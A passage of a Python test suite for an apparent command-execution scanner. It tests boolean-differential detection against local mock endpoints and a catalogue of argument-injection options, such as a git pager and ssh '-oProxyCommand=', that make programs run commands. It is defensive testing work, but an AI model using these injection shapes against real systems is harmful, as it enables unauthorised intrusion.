        self.assertEqual(rcekit.response_shape(200, first),
                         rcekit.response_shape(200, second))

    def test_json_keeps_list_length_and_drops_every_scalar(self):
        """A JSON API has no tags, so the markup reading sees nothing in it and
        every response looks unstable. Measured on a JSON sink, the tag
        skeleton read `unstable` 25 times out of 25 and a shape tree read the
        differential 25 times out of 25."""
        rows = '{"request": "%s", "at": %s, "results": %s}'
        full = rows % ("aaaa", "1.5", '["x", "y"]')
        other = rows % ("bbbb", "9.9", '["p", "q"]')
        empty = rows % ("cccc", "3.3", "[]")
        self.assertEqual(rcekit.response_shape(200, full),
                         rcekit.response_shape(200, other))
        self.assertNotEqual(rcekit.response_shape(200, full),
                            rcekit.response_shape(200, empty))

    def test_a_json_body_is_not_read_as_markup(self):
        kind, _status, _shape = rcekit.response_shape(200, '{"a": "<b>hi</b>"}')
        self.assertEqual(kind, "json")

    def test_malformed_json_falls_back_rather_than_raising(self):
        # The input is whatever a target returned. A signature that raises on a
        # truncated body turns an oracle into an error.
        kind, _status, _shape = rcekit.response_shape(200, '{"a": [1, 2')
        self.assertEqual(kind, "text")

    def test_plain_text_keeps_its_layout_and_not_its_words(self):
        self.assertEqual(rcekit.response_shape(200, "alpha bravo\ncharlie"),
                         rcekit.response_shape(200, "kilo lima\nmike"))
        self.assertNotEqual(rcekit.response_shape(200, "alpha bravo\ncharlie"),
                            rcekit.response_shape(200, "alpha bravo"))

    def test_the_status_is_part_of_the_shape(self):
        # An endpoint that answers 200 to one predicate and 500 to another has
        # answered, whatever the bodies look like.
        self.assertNotEqual(rcekit.response_shape(200, self._page(["a"])),
                            rcekit.response_shape(500, self._page(["a"])))


class BooleanTargets:
    """The sinks the boolean oracle is measured against.

    Every one of them wraps its answer in ordinary page chrome -- a token that
    changes per request, a timestamp, a counter -- because a target without
    that is a target this oracle was never at risk from.
    """

    ROWS = ("alpha", "bravo", "charlie")

    def __init__(self, seed=5):
        self.rng = random.Random(seed)
        self.requests = 0

    def chrome(self, inner):
        self.requests += 1
        return ("<html><head><meta name=csrf content='%08x'></head><body>"
                "<p>generated %d</p>%s<footer>req %d</footer></body></html>"
                % (self.rng.getrandbits(32), self.rng.getrandbits(30), inner,
                   self.rng.getrandbits(20)))

    def _listing(self, rows):
        return "<ul>%s</ul>" % "".join(f"<li>{row}</li>" for row in rows)

    @staticmethod
    def _evaluates(expression):
        """The sink: it evaluates the expression and renders nothing of it.

        A sandbox with no builtins, which is what makes this the shape no
        shipped oracle can reach -- there is no shell, no egress and no value
        in the response."""
        try:
            return bool(eval(expression, {"__builtins__": {}}, {}))  # noqa: S307
        except Exception:
            return False

    # -- the sink the method exists for ------------------------------------
    def evaluating(self, method, path, params, headers, body):
        hit = self._evaluates(params.get("q", ""))
        return (200, self.chrome(self._listing(self.ROWS) if hit
                                 else "<ul></ul><p>no results</p>"))

    def evaluating_json(self, method, path, params, headers, body):
        hit = self._evaluates(params.get("q", ""))
        return (200, json.dumps({"request": "%08x" % self.rng.getrandbits(32),
                                 "results": list(self.ROWS) if hit else []}))

    # -- the three ways it can be lied to ----------------------------------
    def reflecting(self, method, path, params, headers, body):
        """Echoes the payload and evaluates nothing. The naive form of this
        oracle called this target vulnerable in 40 runs out of 40."""
        return (200, self.chrome("<p>searched for: %s</p>%s"
                                 % (params.get("q", ""), self._listing(self.ROWS))))

    def wobbling(self, method, path, params, headers, body):
        """Never reads the payload; its listing varies on its own. The naive
        oracle called this vulnerable in 32 runs out of 40."""
        return (200, self.chrome(
            self._listing(self.ROWS[:self.rng.randint(0, len(self.ROWS))])))

    def caching_degrader(self, switch):
        """The same input-blind degradation, behind a cache keyed on the query
        string -- which is what most GET endpoints sit behind.

        Every probe payload is unique and so stays live. What a cache *can*
        replay is a payload sent more than once, which is why the anchors are
        three different true predicates rather than one repeated: identical
        anchors would be one live request and two replays of it, and the
        closing anchor would agree with the opening one whatever happened in
        between."""
        cache = {}

        def route(method, path, params, headers, body):
            key = params.get("q", "")
            if key in cache:
                return (200, cache[key])
            served = self.degrading_after(switch)(method, path, params, headers, body)
            cache[key] = served[1]
            return served

        return route

    def degrading_after(self, switch):
        """Never reads the payload either, but starts refusing to work
        part-way through -- a rate limiter, a filling log, a pool running out.

        Fired in the order they were built, every true predicate then every
        false one, this target splits the series perfectly: measured at the
        worst switch point of a sweep, an ordered series read as a clean
        finding in 100 runs out of 100."""

        def route(method, path, params, headers, body):
            if self.requests >= switch:
                return (200, self.chrome("<ul></ul><p>slow down</p>"))
            return (200, self.chrome(self._listing(self.ROWS)))

        return route


def _boolean_record(**overrides):
    overrides.setdefault("context", "raw")
    return make_record(**overrides)


class ArgvCatalogueTestCase(unittest.TestCase):
    """Selecting the option shapes, and the discipline the catalogue has to keep.

    `argv` builds nothing until a binary is named, because the option that
    makes a program run a command is specific to that program. The rest of
    these are about the ways a catalogue entry can look fine and test
    nothing."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def _method(self, **config):
        return rcekit.ArgvInjection(self.gen, config)

    def _probes(self, **config):
        return self._method(**config).build_probes(self.rec, random.Random(3))

    def test_nothing_is_built_until_a_binary_is_named(self):
        # Gated on configuration rather than a risk rung: with nothing named
        # there is no option to inject, and naming a tier to raise would answer
        # a question nobody asked.
        self.assertFalse(self._method().applicable(self.rec))
        self.assertEqual(self._probes(), [])
        self.assertTrue(self._method(argv_binaries=("auto",)).applicable(self.rec))

    def test_a_primitive_is_selectable_by_its_binary_as_well_as_its_name(self):
        by_name = [p.carrier for p in self._probes(argv_binaries=("git_pager",))]
        by_binary = [p.carrier for p in self._probes(argv_binaries=("git",))]
        self.assertEqual(by_name, ["git_pager"])
        self.assertEqual(by_binary, ["git_pager"])

    def test_an_unknown_name_is_refused_rather_than_narrowing_the_run(self):
        # A typo that selected nothing would make a run that injected no option
        # at all read exactly like one that tried them and came back clean.
        with self.assertRaises(ValueError) as caught:
            self._method(argv_binaries=("gti",)).build_probes(self.rec, random.Random(1))
        message = str(caught.exception)
        self.assertIn("gti", message)
        self.assertIn("git_pager", message)

    def test_every_probe_carries_a_computed_value_the_payload_does_not(self):
        for probe in self._probes(argv_binaries=("auto",)):
            self.assertNotIn(probe.expected, probe.payload, probe.carrier)
            self.assertIn(probe.forbidden, probe.payload, probe.carrier)
            self.assertTrue(probe.expected.isalnum(), probe.carrier)

    def test_a_probe_carries_no_separator_because_there_is_nothing_to_break_out_of(self):
        # The value *is* an argument. A leading `;` would be part of the
        # option's text, not a break-out, and would stop the option parsing.
        for probe in self._probes(argv_binaries=("auto",)):
            self.assertTrue(probe.payload.startswith("-"),
                            f"{probe.carrier} should start at the option: {probe.payload!r}")

    def test_every_shipped_primitive_is_a_single_argv_element(self):
        # The shape that makes this class reachable is a sink that hands the
        # value over as ONE argument. A two-element option (`-o ProxyCommand=x`)
        # would be inert there while looking like coverage, so the catalogue
        # keeps to attached forms and this fails if one is added.
        for name, spec in self.gen.argv_primitives.items():
            template = spec["template"]
            # The option's *value* is a shell command and may contain spaces;
            # what must not is the option itself, up to the `=` that attaches
            # the value to it. `-o ProxyCommand=x` fails here, `-oProxyCommand=x`
            # passes, and that is the whole distinction.
            option = template.split("=")[0]
            self.assertNotIn(" ", option,
                             f"{name}'s option is split across argv elements: {template!r}")
            self.assertTrue(option.startswith("-"), f"{name} does not start at an option")

    def test_every_shipped_primitive_can_carry_a_command(self):
        # A template with nowhere to put the command can never confirm, and an
        # unconfirmable probe still counts toward the coverage a run reports.
        for name, spec in self.gen.argv_primitives.items():
            self.assertIn("__CMD__", spec["template"], name)
            self.assertTrue(spec.get("binaries"), name)
            self.assertIn(spec.get("sink_env", "unix"), rcekit.SINK_ENVIRONMENTS, name)
            self.assertIn(spec.get("safety", "safe"), rcekit.SAFETY_ORDER, name)
            self.assertTrue(str(spec.get("notes", "")).strip(), f"{name} has no notes")
            # Every entry states what evidence stands behind it. Two entries
            # were shipped on documented behaviour and cut on review: `ssh
            # -oProxyCommand=` and `rsync --rsh=` both work as options and
            # neither can return the value, because one's stdout is the SSH
            # transport and the other's is the rsync protocol stream. The
            # option working is not the bar; the command's stdout reaching the
            # caller is, and it is a property of the program rather than of
            # the option.
            self.assertTrue(str(spec.get("verified", "")).strip(),
                            f"{name} does not say what evidence stands behind it")

    def test_a_primitive_above_the_run_s_safety_tier_is_held_back(self):
        held = self._method(argv_binaries=("auto",), max_safety="safe")
        self.assertTrue(held.build_probes(self.rec, random.Random(3)))
        # Every shipped entry is `safe`; this pins that the ordering is
        # consulted at all, so a stateful entry added later cannot ride in
        # because a detection method built it.
        self.gen.argv_primitives = dict(self.gen.argv_primitives)
        self.gen.argv_primitives["pretend_stateful"] = {
            "binaries": ["x"], "sink_env": "unix", "safety": "stateful",
            "template": "--x=__CMD__", "notes": "test only",
        }
        names = [n for n, _ in self._method(argv_binaries=("auto",),
                                            max_safety="safe")._selected("unix")]
        self.assertNotIn("pretend_stateful", names)
        names = [n for n, _ in self._method(argv_binaries=("auto",),
                                            max_safety="stateful")._selected("unix")]
        self.assertIn("pretend_stateful", names)

    def test_the_method_is_registered_and_reaches_the_execution_tier(self):
        self.assertIs(rcekit.DETECTION_METHODS.get("argv"), rcekit.ArgvInjection)
        self.assertEqual(rcekit.ArgvInjection.tier, rcekit.EXECUTION_TIER)
        self.assertEqual(rcekit.ArgvInjection.question, "execution")


class BooleanOracleTestCase(unittest.TestCase):
    """`/vuln` executes, `/reflect` echoes -- the test every detection method in
    this repository owes, applied to the one oracle with no computed value to
    lean on."""

    def _run(self, route, records=None, config=None, gen=None):
        gen = gen or RCEKit()
        with local_target(route) as base:
            results = gen.run_detection(
                records or [_boolean_record()], url=f"{base}/s?q=FUZZ",
                methods=["boolean"], config=dict(config or {}), timeout=15)
        return gen, results

    def test_a_sink_that_evaluates_the_predicate_is_reported(self):
        targets = BooleanTargets()
        _gen, results = self._run(targets.evaluating)
        self.assertEqual([r["verdict"] for r in results], ["evaluation-sink"])
        self.assertIn("partitioned", results[0]["detail"])

    def test_a_json_sink_is_reported_too(self):
        targets = BooleanTargets()
        _gen, results = self._run(targets.evaluating_json)
        self.assertEqual([r["verdict"] for r in results], ["evaluation-sink"])

    def test_a_target_that_only_reflects_is_negative(self):
        targets = BooleanTargets()
        _gen, results = self._run(targets.reflecting)
        self.assertEqual([r["verdict"] for r in results], ["negative"])

    def test_the_finding_says_it_is_not_execution(self):
        """The evidence line carries the limit, not just the docs.

        Against a sandboxed `eval` sink and against a plain SQLite predicate
        this oracle produced an identical differential in 40 runs each. A
        reader of one finding cannot be expected to know that; the finding has
        to say it."""
        targets = BooleanTargets()
        _gen, results = self._run(targets.evaluating)
        self.assertIn("not execution", results[0]["detail"])


class BooleanNeverConfirmsTestCase(unittest.TestCase):
    """The tier ceiling, stated as behaviour rather than as an attribute.

    `executed` means the target executed the input. This oracle cannot show
    that: it reports a differential, and a query engine comparing two numbers
    produces the same differential. Widening `executed` to include it would
    end the one guarantee the tool rests on.

    The ceiling is `evaluation-sink`, which is a *proven* finding about
    something narrower -- an evaluator consumed the input. It reported
    `needs-review` until 3.0.0, which named the tool's confidence rather than
    the target's behaviour and read as though the measurement had not settled.
    """

    def test_the_class_declares_a_ceiling_below_execution(self):
        self.assertEqual(rcekit.DETECTION_METHODS["boolean"].tier, "evaluation-sink")
        self.assertNotEqual(rcekit.DETECTION_METHODS["boolean"].tier,
                            rcekit.EXECUTION_TIER)

    def test_the_ceiling_is_not_a_confidence_word(self):
        """The whole point of the rename: a settled measurement does not report
        under a tier that says it needs reviewing."""
        self.assertNotEqual(rcekit.DETECTION_METHODS["boolean"].tier,
                            "needs-review")

    def test_no_series_of_any_shape_produces_confirmed(self):
        """Drive `confirm_series` directly across the whole space of answers a
        target could give, including the perfect one."""
        meth = rcekit.DETECTION_METHODS["boolean"](RCEKit(), {})
        probes = meth.build_probes(_boolean_record(), random.Random(1))
        self.assertTrue(probes, "the method built nothing to judge")
        bodies = ("<ul><li>a</li></ul>", "<ul></ul>", "<p>err</p>")
        rng = random.Random(7)
        for trial in range(200):
            series = []
            for probe in probes:
                if probe.phase == "anchor-open" or probe.phase == "anchor-close":
                    body = bodies[0]
                elif trial == 0:
                    # The perfect answer: every true one way, every false the
                    # other. This is the series that earns the method's best
                    # verdict, and its best verdict is still not `executed`.
                    body = bodies[0] if probe.phase == "yes" else bodies[1]
                else:
                    body = rng.choice(bodies)
                series.append((probe, Observation(status=200, body=body)))
            verdict = meth.confirm_series(series)
            with self.subTest(trial=trial):
                self.assertNotEqual(verdict.status, rcekit.EXECUTION_TIER)
        # And the perfect series really did reach the ceiling, so the assertion
        # above is not passing because nothing was ever found.
        best = [(probe, Observation(status=200,
                                    body=bodies[0] if probe.phase != "no" else bodies[1]))
                for probe in probes]
        self.assertEqual(meth.confirm_series(best).status, "evaluation-sink")


class BooleanUnreadableChannelTestCase(unittest.TestCase):
    """A channel that cannot carry one bit is `inconclusive`, never `negative`.

    `negative` asserts the probes reached the target and found nothing. Here
    the probes reached the target and the run could not read an answer out of
    them -- the same false clean `blocked` and `nothing-tested` exist to
    prevent, one oracle further in.
    """

    def _run(self, route, records=None):
        gen = RCEKit()
        with local_target(route) as base:
            return gen.run_detection(records or [_boolean_record()],
                                     url=f"{base}/s?q=FUZZ", methods=["boolean"],
                                     config={}, timeout=15)

    def test_a_response_that_varies_on_its_own_is_inconclusive(self):
        results = self._run(BooleanTargets().wobbling)
        self.assertEqual([r["verdict"] for r in results], ["inconclusive"])

    def test_a_cache_cannot_answer_the_anchors_for_the_target(self):
        """The anchors are three different true predicates, not one sent three
        times, and this is the difference.

        Measured against an input-blind target that degrades mid-series and
        replays any query string it has already answered: identical anchors
        caught it in 36 of 39 runs live and in **0 of 39** behind the cache --
        the guard was not weakened, it was switched off. Distinct payloads are
        each a live request, so the check measures the target."""
        targets = BooleanTargets()
        results = self._run(targets.caching_degrader(2 + 4 * 2))
        self.assertEqual([r["verdict"] for r in results], ["inconclusive"])

    def test_every_anchor_is_a_different_predicate(self):
        meth = rcekit.DETECTION_METHODS["boolean"](RCEKit(), {})
        probes = meth.build_probes(_boolean_record(), random.Random(5))
        anchors = [p.payload for p in probes if p.phase.startswith("anchor")]
        self.assertEqual(len(anchors), 3)
        self.assertEqual(len(set(anchors)), 3,
                         "a repeated anchor payload is one a cache can replay")

    def test_a_target_that_degrades_mid_series_is_not_a_finding(self):
        """The anchor either side, which is the guard that earned its place
        last: shuffling alone still left 2 false findings in 100, because a
        shuffle can land separable by chance. A target that moved during the
        series cannot answer the closing anchor the way it answered the
        opening one."""
        targets = BooleanTargets()
        # Two opening anchors, then the series: the switch is placed exactly
        # where a true-then-false ordering would split cleanly.
        results = self._run(targets.degrading_after(2 + 4 * 2))
        self.assertEqual([r["verdict"] for r in results], ["inconclusive"])
        self.assertIn("moved while the series", results[0]["detail"])


class BooleanConnectiveTestCase(unittest.TestCase):
    """`AND` is safe, `OR` is not, and both are needed.

    Measured: `AND` differentiates only where the application's own predicate
    is true and `OR` only where it is false, so they are complements. And a
    true predicate `OR`-ed into a `DELETE ... WHERE` took a table from 3 rows
    to 0, where the same predicate `AND`-ed into it left all 3.
    """

    def _probes(self, config=None):
        meth = rcekit.DETECTION_METHODS["boolean"](RCEKit(), dict(config or {}))
        return meth, meth.build_probes(_boolean_record(), random.Random(3))

    def test_every_or_shape_asks_for_the_top_rung(self):
        meth, probes = self._probes()
        ors = [p for p in probes if p.carrier in ("or", "or-word")]
        self.assertTrue(ors, "no OR shapes were built")
        for probe in ors:
            with self.subTest(carrier=probe.carrier):
                self.assertEqual(meth.probe_safety(probe), "stateful")

    def test_no_and_shape_asks_for_more_than_safe(self):
        meth, probes = self._probes()
        ands = [p for p in probes if p.carrier in ("bare", "and", "and-word")]
        self.assertTrue(ands)
        for probe in ands:
            with self.subTest(carrier=probe.carrier):
                self.assertEqual(meth.probe_safety(probe), "safe")

    def test_the_default_run_holds_the_or_shapes_back_by_name(self):
        gen = RCEKit()
        targets = BooleanTargets()
        with local_target(targets.evaluating) as base:
            gen.run_detection([_boolean_record()], url=f"{base}/s?q=FUZZ",
                              methods=["boolean"], config={}, timeout=15)
        self.assertGreater(gen.safety_held_probes, 0)
        named = " ".join(gen.safety_held_reasons)
        self.assertIn("boolean/or", named)
        self.assertIn("--verify-active-risk stateful", named)

    def test_raising_the_rung_sends_them(self):
        # A coverage hole is a false negative wearing a safety label, so the OR
        # shapes ship -- behind the flag, and they really do go when it is set.
        gen = RCEKit()
        targets = BooleanTargets()
        with local_target(targets.evaluating) as base:
            gen.run_detection([_boolean_record()], url=f"{base}/s?q=FUZZ",
                              methods=["boolean"],
                              config={"max_safety": "stateful"}, timeout=15)
        self.assertEqual(gen.safety_held_probes, 0)


class BooleanSeriesShapeTestCase(unittest.TestCase):
    """How the series is built: the pair floor, the ordering, and the anchors.

    Each of these is a measured false-finding rate rather than a preference.
    """

    def _probes(self, config=None, record=None, seed=3):
        meth = rcekit.DETECTION_METHODS["boolean"](RCEKit(), dict(config or {}))
        return meth, meth.build_probes(record or _boolean_record(), random.Random(seed))

    def test_a_connective_never_runs_at_a_single_pair(self):
        """One pair claimed a differential on an ordinary noisy target in 46 of
        200 runs. Two claimed none in 200. There is no honest rung below two,
        so `--probe-depth quick` trades four for two and never for one."""
        self.assertGreaterEqual(min(rcekit.DETECTION_METHODS["boolean"].PAIRS.values()), 2)
        for depth in ("quick", "full"):
            meth, probes = self._probes({"probe_depth": depth})
            for name, _form, _rung in meth.CONNECTIVES:
                built = [p for p in probes if p.carrier == name]
                with self.subTest(depth=depth, connective=name):
                    self.assertGreaterEqual(len(built), 4)
                    self.assertEqual(sum(1 for p in built if p.phase == "yes"),
                                     sum(1 for p in built if p.phase == "no"))

    def test_a_connective_thinned_below_the_floor_is_skipped_not_graded_down(self):
        """A profile or a rung can remove probes after they are built. Judging
        a connective on what survives would put the run back at the pair count
        the measurement rejected, silently and only for the operator who
        narrowed the run."""
        meth, probes = self._probes()
        bare = [p for p in probes if p.carrier == "bare"]
        # One pair left, answering perfectly.
        thinned = [next(p for p in bare if p.phase == "yes"),
                   next(p for p in bare if p.phase == "no")]
        series = [(p, Observation(status=200, body="<ul><li>a</li></ul>"))
                  for p in probes if p.phase == "anchor-open" or p.phase == "anchor-close"]
        series += [(p, Observation(status=200,
                                   body="<ul><li>a</li></ul>" if p.phase == "yes"
                                        else "<ul></ul>"))
                   for p in thinned]
        self.assertEqual(meth.confirm_series(series).status, "negative")

    def test_a_floor_on_the_total_is_not_a_floor_on_each_side(self):
        """Three true probes and one false one clear a floor counted across
        both sides -- and then the false side agrees with itself because there
        is only one of it. That is the single-pair answer arriving by the back
        door, on the half where a target gets to look clean."""
        meth, probes = self._probes()
        bare = [p for p in probes if p.carrier == "bare"]
        thinned = [p for p in bare if p.phase == "yes"][:3]
        thinned += [p for p in bare if p.phase == "no"][:1]
        series = [(p, Observation(status=200, body="<ul><li>a</li></ul>"))
                  for p in probes if p.phase in ("anchor-open", "anchor-close")]
        series += [(p, Observation(status=200,
                                   body="<ul><li>a</li></ul>" if p.phase == "yes"
                                        else "<ul></ul>"))
                   for p in thinned]
        self.assertEqual(meth.confirm_series(series).status, "negative")

    def test_the_series_is_not_fired_in_truth_order(self):
        """Every true predicate and then every false one is the one ordering a
        target can answer by accident. At the worst switch point of a swept
        degradation, an ordered series read as a clean finding in 100 runs out
        of 100 -- from a target that never looked at the payload."""
        _meth, probes = self._probes()
        answers = [p.phase for p in probes if p.phase in ("yes", "no")]
        ordered = sorted(answers, key=lambda phase: phase != "yes")
        self.assertNotEqual(answers, ordered,
                            "the probes go out in truth order, so a target that "
                            "degrades during the run reads as a finding")

    def test_the_firing_order_is_not_the_same_twice(self):
        """And the order is drawn per run rather than fixed.

        The build order alone is already interleaved, so this is the narrower
        thing the shuffle adds: a target cannot learn the sequence, and two
        runs against the same endpoint do not present it the same series."""
        orders = set()
        for seed in range(8):
            _meth, probes = self._probes(seed=seed)
            orders.add(tuple(p.phase for p in probes))
        self.assertGreater(len(orders), 1,
                           "every run fires the same sequence of true and false probes")

    def test_the_series_is_anchored_at_both_ends(self):
        _meth, probes = self._probes()
        phases = [p.phase for p in probes]
        self.assertEqual(phases[:2], ["anchor-open", "anchor-open"],
                         "nothing measures whether the channel is steady before the series")
        self.assertEqual(phases[-1], "anchor-close",
                         "nothing measures whether it stayed steady during the series")

    def test_a_false_predicate_is_the_same_length_as_a_true_one(self):
        """Matched lengths, so a validator that rejects long values or a filter
        that counts characters cannot answer in the target's place."""
        meth, _probes = self._probes()
        rng = random.Random(11)
        for _ in range(200):
            seed = rng.randrange(1 << 30)
            yes = meth._predicate(random.Random(seed), True)
            no = meth._predicate(random.Random(seed), False)
            self.assertEqual(len(yes), len(no), (yes, no))
            self.assertNotEqual(yes, no)


class BooleanScalarChannelTestCase(unittest.TestCase):
    """The scalar channel: one bit of a JSON answer, read off the same probes.

    `response_shape` drops every scalar a document carried, which is what keeps
    a request id from making two identical answers look different -- and which
    made `{"allowed":true}` and `{"allowed":false}` the same shape. This channel
    reads those values back, and because a scalar is exactly the kind of thing
    that moves on its own, it is guarded harder than the shape channel: a floor
    of four pairs and a confirming wave on fresh operands, both of which the
    measurement in the class docstring picked.

    The tests that matter here are the quiet ones. A request id, a timestamp and
    a counter must not partition, and the method must still be able to report a
    clean negative.
    """

    PRED = re.compile(r"(\d{4})\*(\d{4})==(\d+)")

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    @classmethod
    def _truth(cls, payload):
        found = cls.PRED.search(payload or "")
        if not found:
            return None
        a, b, claimed = (int(g) for g in found.groups())
        return a * b == claimed

    def _run(self, render, **config):
        """`render(truth, state) -> dict` becomes the JSON body."""
        state = {"n": 0}

        def route(method, path, params, headers, body):
            state["n"] += 1
            return 200, json.dumps(render(self._truth(params.get("q", "")), state))

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["boolean"],
                config=config, timeout=15)
        return results

    # -- what it is for ------------------------------------------------------

    def test_a_sink_that_renders_one_bit_of_its_answer_is_reported(self):
        results = self._run(lambda truth, state: {"allowed": bool(truth),
                                                  "id": state["n"]})
        self.assertEqual({r["verdict"] for r in results}, {"evaluation-sink"},
                         f"details were {[r['detail'][:80] for r in results]}")
        detail = results[0]["detail"]
        self.assertIn("JSON scalar at allowed", detail)
        self.assertIn("twice over on fresh operands", detail)
        self.assertIn("not execution", detail,
                      "the ceiling has to be disclaimed in the evidence line")

    def test_the_shape_channel_wins_and_spends_no_confirming_wave(self):
        """A whole response partitioning is the stronger reading of the same
        series. The scalar channel is not consulted and its wave is not sent."""
        def render(truth, state):
            # The *shape* differs: one answer carries a list the other does not.
            return {"rows": [1, 2, 3]} if truth else {"rows": []}

        results = self._run(render)
        self.assertEqual({r["verdict"] for r in results}, {"evaluation-sink"})
        self.assertIn("response shape partitioned", results[0]["detail"])
        self.assertLessEqual(self.gen.delivered_probes, 28,
                             "a confirming wave went out after the shape channel had "
                             "already answered")

    # -- the quiet ones ------------------------------------------------------

    def test_a_request_id_does_not_partition(self):
        results = self._run(lambda truth, state: {"allowed": True,
                                                  "id": state["n"] * 7919})
        self.assertEqual({r["verdict"] for r in results}, {"negative"},
                         f"details were {[r['detail'][:80] for r in results]}")

    def test_a_timestamp_does_not_partition(self):
        results = self._run(lambda truth, state: {"ts": 1700000000 + state["n"]})
        self.assertEqual({r["verdict"] for r in results}, {"negative"})

    def test_a_counter_does_not_partition(self):
        results = self._run(lambda truth, state: {"rows": state["n"]})
        self.assertEqual({r["verdict"] for r in results}, {"negative"})

    def test_a_scalar_carrying_the_predicate_back_is_reflection(self):
        def route(method, path, params, headers, body):
            return 200, json.dumps({"query": params.get("q", ""), "rows": 0})

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["boolean"], timeout=15)
        self.assertEqual({r["verdict"] for r in results}, {"negative"},
                         f"details were {[r['detail'][:80] for r in results]}")

    def test_a_plain_text_body_is_not_read_for_scalars(self):
        """JSON only, and deliberately: a path is a stable identity for "the
        same value" and a text body has none."""
        def route(method, path, params, headers, body):
            return 200, "allowed yes" if self._truth(params.get("q", "")) else "allowed no"

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["boolean"], timeout=15)
        # The *shape* channel may answer here -- a word count differs -- and
        # that is its business. What must not happen is a scalar claim, which
        # the evidence line opens with. Matched on that opening rather than on
        # the words "JSON scalar", which the negative message also carries.
        for row in results:
            self.assertFalse(row["detail"].startswith("the JSON scalar at "),
                             f"a text body produced a scalar claim: {row['detail'][:80]}")

    # -- the floor and the wave ----------------------------------------------

    def test_the_channel_is_not_asked_at_quick_depth_and_says_so(self):
        results = self._run(lambda truth, state: {"allowed": bool(truth)},
                            probe_depth="quick")
        self.assertEqual({r["verdict"] for r in results}, {"negative"})
        self.assertIn("was not asked", results[0]["detail"])
        self.assertIn("--probe-depth full", results[0]["detail"],
                      "a channel that could not answer has to name what would let it")

    def test_a_clean_target_pays_for_no_confirming_wave(self):
        results = self._run(lambda truth, state: {"rows": 0})
        self.assertEqual({r["verdict"] for r in results}, {"negative"})
        self.assertLessEqual(self.gen.delivered_probes, 28,
                             "a confirming wave went out on a target that screened clean")

    # -- the guards, directly -------------------------------------------------

    def _series(self, values, pairs=4):
        """A synthetic wave: `values` maps a phase to the scalar it answered."""
        method = rcekit.BooleanDifferential(self.gen, {"probe_depth": "full"})
        series = []

        def row(phase, value, carrier=None):
            series.append((rcekit.Probe(payload="1234*5678==7006652", expected="",
                                        phase=phase, carrier=carrier),
                           Observation(status=200,
                                       body=json.dumps({"allowed": value}))))

        for _ in range(2):
            row("anchor-open", values["anchor"])
        for index in range(pairs):
            row("yes", values["yes"][index % len(values["yes"])], "bare")
            row("no", values["no"][index % len(values["no"])], "bare")
        row("anchor-close", values["anchor"])
        return method, series

    def test_a_path_with_three_values_is_never_a_one_bit_channel(self):
        method, series = self._series(
            {"anchor": True, "yes": [True], "no": [False]})
        self.assertIsNotNone(method._scalar_claim(series),
                             "precondition: two values partition")
        method, series = self._series(
            {"anchor": True, "yes": [True], "no": [False, None]})
        self.assertIsNone(method._scalar_claim(series),
                          "a path taking three values is drift, not one bit")

    def test_the_true_half_has_to_agree_with_the_anchors(self):
        method, series = self._series(
            {"anchor": False, "yes": [True], "no": [False]})
        self.assertIsNone(
            method._scalar_claim(series),
            "the anchors are true predicates, so a partition whose true half "
            "disagrees with them is not a partition along truth")

    def test_the_floor_is_the_scalar_channel_own(self):
        method, series = self._series(
            {"anchor": True, "yes": [True], "no": [False]}, pairs=3)
        self.assertIsNone(method._scalar_claim(series),
                          f"three pairs is below SCALAR_MIN_PAIRS "
                          f"({rcekit.BooleanDifferential.SCALAR_MIN_PAIRS})")
        self.assertEqual(rcekit.BooleanDifferential.MIN_PAIRS, 2,
                         "the shape channel's floor is not the scalar channel's")


class BooleanCarrierScopeTestCase(unittest.TestCase):
    """Where the series runs, and where running it again would ask a question
    whose answer cannot differ."""

    def test_one_series_per_context_however_many_environments(self):
        """A predicate carries no shell dialect, so the probes for `unix` and
        for `windows` in the same context are the same bytes -- and the
        aggregate branch, unlike the per-probe one, has no payload
        de-duplication to notice."""
        gen = RCEKit()
        targets = BooleanTargets()
        records = [_boolean_record(environment=env)
                   for env in ("unix", "windows", "powershell")]
        with local_target(targets.evaluating) as base:
            results = gen.run_detection(records, url=f"{base}/s?q=FUZZ",
                                        methods=["boolean"], config={}, timeout=15)
        self.assertEqual(len(results), 1, [r["verdict"] for r in results])
        one_series = RCEKit().estimate_detection_probes(
            [_boolean_record()], ["boolean"], {})
        self.assertEqual(gen.delivered_probes, one_series)

    def test_a_context_that_carries_code_is_not_offered_a_predicate(self):
        """Where the injected input is code -- a statement the context breaks
        out into, or the command itself -- a bare comparison has no observable
        effect, so the probe would be spent asking nothing."""
        meth = rcekit.DETECTION_METHODS["boolean"](RCEKit(), {})
        for context in ("sql", "javascript", "php", "shell_single_quoted",
                        "shell_subshell", "unix_shell", "windows_cmd", "powershell"):
            with self.subTest(context=context):
                self.assertFalse(meth.applicable(_boolean_record(context=context)))

    def test_a_context_that_wraps_the_value_is_offered_one(self):
        """The other half, and the one the first attempt at this got wrong.

        Reading "does the context have a prefix" as "does it break out of a
        statement" refused `attribute`, `attribute_unquoted`, `xml_cdata` and
        `yaml` -- four contexts whose delimiters open and close *around* the
        value, leaving a predicate exactly where a predicate belongs. It also
        offered the three shell dialects, which have no delimiters at all and
        run the value as a command."""
        meth = rcekit.DETECTION_METHODS["boolean"](RCEKit(), {})
        for context in ("raw", "json", "xml", "yaml", "attribute",
                        "attribute_unquoted", "xml_cdata", "http_header"):
            with self.subTest(context=context):
                self.assertTrue(meth.applicable(_boolean_record(context=context)))

    def test_every_shipped_context_has_been_classified(self):
        """A context added to the corpus and never classified would default to
        the predicate side, which is the direction that spends requests on a
        sink that cannot answer. Enumerated here so adding one fails until
        somebody decides which side it is on."""
        shipped = set(RCEKit().contexts)
        code = set(rcekit.CODE_POSITION_CONTEXTS)
        self.assertEqual(
            code - shipped, set(),
            "CODE_POSITION_CONTEXTS names a context the corpus no longer ships")
        self.assertEqual(
            sorted(shipped - code),
            ["attribute", "attribute_unquoted", "graphql_string", "graphql_variable",
             "html", "http_header", "json", "raw", "xml", "xml_cdata", "yaml"],
            "a context was added or moved and nothing decided whether a boolean "
            "predicate can live in it")

    def test_the_cost_line_matches_what_the_run_sends(self):
        """The estimate is what an operator on a monitored engagement sees
        before anything is fired. An aggregate method whose series is built
        once per context is exactly the shape that has made it wrong before."""
